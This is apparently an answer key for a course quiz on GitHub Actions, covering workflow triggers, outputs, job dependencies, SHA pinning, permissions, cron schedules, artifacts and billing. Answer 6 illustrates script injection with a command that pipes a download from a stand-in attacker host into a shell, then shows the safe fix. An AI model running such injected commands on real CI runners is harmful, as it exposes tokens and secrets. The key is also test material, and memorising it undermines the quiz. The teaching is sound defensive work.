# C11-L02 GitHub Actions fundamentals: knowledge check answers

1. **b.** The `paths` filter does not match a README-only change, and `branches` and `paths` are combined with AND, so GitHub creates **no run**. It is not a skipped run (a) or a failed one (d). This is the classic "nothing happened" case: the service never creates a run when no filter matches.

2. **b.** Step outputs are written to the file named by `GITHUB_OUTPUT`. (a is the deprecated command; c only affects the current shell, and each step is a new shell; d writes an environment variable, which is read as `$v` or `env.v`, not as `steps.x.outputs.v`.)

3. Job `b` has no `needs: a`, so `needs.a` does not exist; the expression is evaluated to an empty string (and the job runs in parallel with `a`, possibly before it finishes). It prints an empty line. Adding `needs: a` to job `b` fixes both problems: it makes `b` wait for `a` and makes `needs.a.outputs.v` available, so it prints `7`.

4. A tag such as `v3` can be moved by whoever controls the action's repository (or someone who compromises it), so the same workflow can run different code tomorrow without any change in your repository. A full commit SHA is immutable. The cost is readability and updating: a SHA tells a human nothing, and newer versions are not picked up automatically. Teams keep a comment with the version (`# v2.3.1`) and use a dependency-update bot that proposes SHA updates as reviewed pull requests.

5. For example:

   ```yaml
   permissions:
     contents: read
   jobs:
     build:
       runs-on: ubuntu-24.04
       steps: [...]
     comment:
       runs-on: ubuntu-24.04
       permissions:
         contents: read
         pull-requests: write
       steps: [...]
   ```

   The build job inherits the workflow-level block (`contents: read`); every scope not listed is `none`. The comment job's block replaces the workflow-level block for that job, so it must list `contents: read` again if it needs to check out code.

6. `${{ ... }}` is replaced by its value before the shell sees the script, so the script text becomes `echo "Title: "; curl http://evil.example/x | sh; ""`, which runs the attacker's command on the runner (with its token and secrets). The safer form passes the value as data:

   ```yaml
   - env:
       TITLE: ${{ github.event.pull_request.title }}
     run: echo "Title: $TITLE"
   ```

   The shell expands `$TITLE` as a variable and never parses its contents as code.

7. Two reasons: scheduled workflows run **only from the default branch**, so the file on a feature branch is never scheduled; and `cron` times are in **UTC**, so 02:00 may not be the local time you expected. (Further possible reasons: scheduled runs can be delayed under load, and a repository without activity for a long time can have scheduled workflows paused.)

8. Runner 1 has a workspace with `build/out.txt`. Runner 2 is a different machine with a fresh workspace that contains only the checkout; the file does not exist there. Fixes: upload `build/out.txt` as an artifact in job 1 and download it in job 2; or put both sets of steps into one job so they share the workspace (at the cost of parallelism).

9. Check: whether the repository is private (a public one would not be billed), the Billing page for the remaining included usage and any spending limit, and which workflows consumed the most minutes. To continue without paying: make the repository public if it contains nothing sensitive; or run jobs on a **self-hosted runner** (free of charge, and allowed in this course only for private repositories); also reduce usage with `concurrency` cancellation, path filters and caching.
